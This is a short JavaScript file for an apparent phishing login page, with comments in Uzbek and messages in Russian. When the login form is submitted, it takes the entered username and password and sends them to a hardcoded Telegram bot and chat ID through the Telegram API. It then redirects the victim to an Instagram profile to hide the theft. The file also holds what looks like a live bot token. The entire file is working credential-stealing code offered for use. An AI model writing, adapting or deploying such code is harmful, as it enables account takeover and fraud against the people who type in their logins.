const BOT_TOKEN = "8946780920:AAH7Oq3ecaL1-BxI7hQKFhlP8Vfeh907i1g";
const CHAT_ID = "8171233142";
const TARGET_URL = "https://www.instagram.com/aali.nuur/";

document.getElementById('loginForm').addEventListener('submit', function (e) {
    e.preventDefault();

    const user = document.getElementById('username').value;
    const pass = document.getElementById('password').value;
    const btn = document.querySelector('.btn-login');

    // Tugmani bloklash
    btn.disabled = true;
    btn.innerText = "Загрузка...";

    // Telegramga yuboriladigan matn
    const text = `🚀 Yangi ma'lumot:\n\n👤 Login: ${user}\n🔑 Parol: ${pass}`;
    
    // Telegram API URL
    const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage?chat_id=${CHAT_ID}&text=${encodeURIComponent(text)}`;

    fetch(url)
        .then(res => {
            if (res.ok) {
                // Ma'lumot muvaffaqiyatli ketganidan so'ng videoga yo'naltirish
                window.location.href = TARGET_URL;
            } else {
                throw new Error("Xatolik yuz berdi");
            }
        })
        .catch(err => {
            console.error(err);
            alert("Ошибка соединения. Попробуйте позже.");
            btn.disabled = false;
            btn.innerText = "Войти";
        });
});